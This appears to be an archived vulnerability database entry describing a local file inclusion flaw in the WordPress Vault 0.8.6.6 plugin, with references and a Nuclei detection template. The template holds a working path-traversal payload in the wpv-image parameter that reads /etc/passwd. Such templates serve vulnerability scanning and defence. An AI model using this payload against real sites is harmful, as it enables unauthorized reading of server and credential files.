---
title: 'wp-vault-local-file-inclusion: WordPress Vault 0.8.6.6 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Vault
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-vault-lfi.yaml
biupoc_url: https://poc.biu.life/ti/da1gwmtuXRNeSFZhjYsK3scmEEHl2HLc8rHW5jdItIBNWIgDX0LUMghMhKoxADrCqJp3hpq-c28-japC5DXyLaVOTMYFdNnTiVkfziG2eV7LvpGHQF7zA4XA
references:
- https://www.exploit-db.com/exploits/40850
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-vault-local-file-inclusion-0-8-6-6/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-vault/wp-vault-0866-local-file-inclusion
- https://wpscan.com/vulnerability/99f98dda-14cf-43fb-bc6c-123f78b44ea7/
- https://patchstack.com/database/wordpress/plugin/wp-vault/vulnerability/wordpress-vault-plugin-0-8-6-6-local-file-inclusion
- https://007software.net/wordpress-wp-vault-0-8-6-6-local-file-inclusion/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-vault
- https://wpscan.com/plugin/wp-vault/
---

# wp-vault-local-file-inclusion: WordPress Vault 0.8.6.6 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/da1gwmtuXRNeSFZhjYsK3scmEEHl2HLc8rHW5jdItIBNWIgDX0LUMghMhKoxADrCqJp3hpq-c28-japC5DXyLaVOTMYFdNnTiVkfziG2eV7LvpGHQF7zA4XA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Vault
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Vault 0.8.6.6 is vulnerable to local file inclusion.

## PoC

```yaml
id: wp-vault-local-file-inclusion

info:
  name: WordPress Vault 0.8.6.6 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Vault 0.8.6.6 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/40850
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,edb,wp-plugin,wordpress,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?wpv-image=..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200b958d1a5f1d9eb1c17acb8acbd00e7ded2d804fd3d576ab4d13142ef16f4c59022100f5a5ac1d03cd1e181b99658d9172ce5508833483968be8017370ee283ba61181:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-vault-local-file-inclusion-wordpress-vault-0-8-6-6-local-file-inclusion.yaml`](../../pocs/2025/2025_wp-vault-local-file-inclusion-wordpress-vault-0-8-6-6-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-vault-lfi.yaml
- https://www.exploit-db.com/exploits/40850
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wp-vault-local-file-inclusion-0-8-6-6/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-vault/wp-vault-0866-local-file-inclusion
- https://wpscan.com/vulnerability/99f98dda-14cf-43fb-bc6c-123f78b44ea7/
- https://patchstack.com/database/wordpress/plugin/wp-vault/vulnerability/wordpress-vault-plugin-0-8-6-6-local-file-inclusion
- https://007software.net/wordpress-wp-vault-0-8-6-6-local-file-inclusion/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wp-vault
- https://wpscan.com/plugin/wp-vault/
